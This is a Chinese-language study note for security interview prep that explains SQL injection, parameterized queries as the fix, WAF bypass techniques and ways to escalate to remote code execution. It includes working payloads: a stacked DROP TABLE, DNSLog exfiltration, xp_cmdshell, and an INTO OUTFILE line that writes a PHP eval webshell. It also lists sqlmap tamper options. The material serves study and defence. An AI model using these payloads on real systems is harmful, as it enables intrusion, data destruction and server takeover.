# SQL 注入原理深挖 — 预编译、WAF 绕过与 RCE（面经实战篇）

> 2026-12-03 面经学习笔记。承接 [DVWA 入门篇](sql-injection-dvwa.md)，把面试高频追问的「原理 → 预编译 → WAF 绕过 → RCE」一条线打通。

---

## 一、原理深挖：数据与指令未分离

一句话原理：**后端把用户输入以字符串拼接的方式拼进 SQL 语句，数据库解析时无法区分哪部分是数据、哪部分是指令，攻击者可以用 SQL 元字符改变原有语义。**

```text
搜索框输入 ' OR 1=1 --
   ↓ ① 浏览器封装进 HTTP 请求（无辜）
   ↓ ② Web 后端取出参数，字符串拼接：
      sql = "SELECT * FROM users WHERE name='" + 输入 + "'"
      （数据和代码混在一条字符串里了）
   ↓ ③ 把拼好的整条字符串发给数据库
   ↓ ④ 数据库按 SQL 语法解析执行 —— 注入发生的"现场"
```

注意层次归属：浏览器无辜、数据库无罪，**凶手是 Web 应用的拼接代码**——拼接导致「数据与指令的边界」在进入数据库之前就丢失了。

### 字符型 vs 数字型注入点

| 类型 | 语句形态 | payload 特点 |
|---|---|---|
| 字符型 | `WHERE name = '输入'` | 需要先闭合引号：`' OR '1'='1` 或 `' OR 1=1 -- ` |
| 数字型 | `WHERE id = 输入` | 直接进语法区：`1 OR 1=1`（探测用 `1 AND 1=1` / `1 AND 1=2`） |

## 二、回显与注入流派

**回显** = 服务器把查询结果/报错信息显示回 HTTP 响应。有回显走 UNION/报错，无回显（盲注）走布尔/时间。

| 流派 | payload 特征 | 适用场景 |
|---|---|---|
| 联合查询 UNION | `UNION SELECT 1,user(),3` | 有回显位 |
| 报错注入 | `extractvalue(1,concat(0x7e,(查询)))`、`updatexml(...)`、`floor(rand(0)*2)` | 报错信息回显 |
| 布尔盲注 | `AND ascii(substr((查询),1,1))>64` | 只有正常/异常两种状态 |
| 时间盲注 | `AND if(条件,sleep(5),0)`、`WAITFOR DELAY '0:0:5'` | 只看响应耗时 |
| 堆叠注入 | `1'; DROP TABLE users; --` | 支持多语句执行 |
| 带外 OOB | `LOAD_FILE(concat('\\\\',(查询).'.dnslog.cn\\a'))` | DNSLog 外带数据 |

## 三、预编译与参数化：为什么能防注入

### 拼接（有漏洞）vs 参数化（安全）

```python
# ❌ 拼接：数据混进 SQL 文本，参与语法解析
sql1 = "SELECT * FROM users WHERE name = '" + attack + "'"
db.execute(sql1)

# ✅ 参数化：SQL 模板与数据分两个"通道"传入
sql2 = "SELECT * FROM users WHERE name = ?"   # 模板里只有占位符
db.execute(sql2, (attack,))                    # 数据在参数通道里
```

### 完整可跑的对比实验（Python 自带 sqlite3）

```python
import sqlite3
db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE users (id INTEGER, name TEXT, secret TEXT)")
db.execute("INSERT INTO users VALUES (1, 'zhangsan', '张三的密码')")
db.execute("INSERT INTO users VALUES (2, 'lisi', '李四的密码')")

attack = "' OR '1'='1"

# 写法一：拼接 —— 全表泄露
sql1 = "SELECT * FROM users WHERE name = '" + attack + "'"
# 拼好的 SQL: SELECT * FROM users WHERE name = '' OR '1'='1'  → 恒真
for row in db.execute(sql1):
    print("查到：", row)   # 两个人的密码全部返回 💀

# 写法二：预编译 —— 无事发生
sql2 = "SELECT * FROM users WHERE name = ?"
rows = list(db.execute(sql2, (attack,)))   # 攻击输入被当成一个普通名字
print(rows)   # [] ✅
```

### 本质：两条通道

```text
❌ 拼接：只有一条通道 —— 数据和 SQL 挤在同一个字符串里
   → 数据库只能按语法解析整条文本，' 和 OR 都成了语法

✅ 预编译：两条通道
   通道A：SQL 模板文本（编译定死语法结构，? 是"值槽"）
   通道B：参数值（走协议里的绑定值消息，不是 SQL 文本）
   → 数据库把值填进值槽，全程不解析它
```

**根本层表述**（面试杀手锏）：一条文本通道传输时，数据与指令的边界信息已经丢失，数据库只能按语法解析一切；参数化通过独立的参数通道和类型信息把这个边界保留到执行时刻，数据物理上不可能变成指令。

### 预编译防不住什么

| 场景 | 原因 | 对策 |
|---|---|---|
| 表名/列名 `SELECT * FROM ?` | 是语法不是值，无法参数化 | 白名单校验 |
| `ORDER BY ?` | 同上 | 白名单（asc/desc） |
| 二次注入 | 取出后又拼接使用 | 取出后同样参数化 |

## 四、WAF 绕过五类

核心思想：**WAF 靠正则/特征匹配，数据库靠真正的解析器——构造在 WAF 眼里无害、在数据库眼里有效的 payload。**

| 类别 | 技巧 | 例子 |
|---|---|---|
| ① 变形混淆 | 大小写 | `UnIoN SeLeCt` |
| | 内联注释 | `UN/*!50000*/ION`、`UNION/**/SELECT` |
| | 双写 | `ununionion selselectect`（防"只删一次"） |
| ② 编码变形 | 双重 URL 编码 | `%2527` |
| | 等价函数 | `concat(0x27,0x31)`、`char(39)` |
| | 宽字节 | `%df'`（GBK 吃掉转义反斜杠） |
| ③ 等价替换 | 空格 → `/**/` `%09` `%0b` 括号 | `select(1)` |
| | `=` → `like` / `regexp` / `between` | `1 like 1` |
| | `and`/`or` → `&&` / `\|\|` | |
| ④ 协议层 | 分块传输 | `Transfer-Encoding: chunked` 拆碎特征 |
| | HPP 参数污染 | `?id=1&id=-1 union select...` |
| | 超长垃圾参数填充 | 超出 WAF 检测长度上限 |
| ⑤ 工具化 | sqlmap tamper | `--tamper=space2comment,randomcase,between,charencode` |

这些技巧**对所有注入流派通用**（报错、盲注、堆叠同样适用）。实战先做 WAF 指纹，再针对性选姿势。

## 五、SQL 注入到 RCE：三条路线

```text
SQL 注入（数据库权限）
   ├─ 路线A：数据库命令执行功能 → 直接 RCE
   ├─ 路线B：写文件出 webshell → 蚁剑/冰蝎上线
   └─ 路线C：拖库拿管理员密码 → 后台上传/模板注入 → RCE
```

| 数据库 | 命令执行路径 | 说明 |
|---|---|---|
| SQL Server | `EXEC xp_cmdshell 'whoami'` | 2005+ 默认禁用，可 `sp_configure` 先开启再执行 |
| PostgreSQL | `COPY (SELECT '') TO PROGRAM 'bash -c "..."'` | 9.3+ 超级用户 |
| MySQL | UDF 提权：写 `udf.dll` 进 plugin 目录 + `CREATE FUNCTION` | 无直接命令执行 |
| Oracle | Java 存储过程 `DBMS_SCHEDULER` | 提一句即可 |

**通用路线 B：MySQL `INTO OUTFILE` 写 webshell**：

```sql
' UNION SELECT 1,'<?php eval($_POST[1]);?>',3 INTO OUTFILE '/var/www/html/a.php' -- 
```

成立四条件（面试必背）：① FILE 权限 ② `secure_file_priv` 未限制 ③ 知道网站物理路径 ④ 目录可写且会被解析。

## 六、修复建议

1. **预编译/参数化查询**（根治，数据与指令分离）
2. 无法参数化的语法位置（表名/排序）用**白名单校验**
3. 最小权限数据库账号、统一错误处理不回显报错
4. WAF 作为纵深防御，**不能只靠 WAF**

## 七、面试追问速查

- **deleteMe 式问题：用了 `PreparedStatement` 但还是拼接，能防吗？** 不能——防注入看"用户数据走哪条通道"，不是用了哪个 API 的壳。
- **`execute(拼接sql, ())` 传空元组呢？** 不能——数据在拼接时已进 SQL 文本通道，照常被解析。
- **预编译和"转义"的区别？** 转义是把 `'` 变 `\'` 修补文本，绕过手法多（宽字节等）；预编译是让数据根本进不了语法层。
- **WAF 绕过和修复的关系？** WAF 是创可贴，参数化是缝针——报告里修复建议永远写参数化。

## 参考

- DVWA 靶场实操：[SQL 注入 DVWA 入门](sql-injection-dvwa.md)
- 本篇实验脚本：`sql_demo.py`（本地自建，sqlite3 免安装）
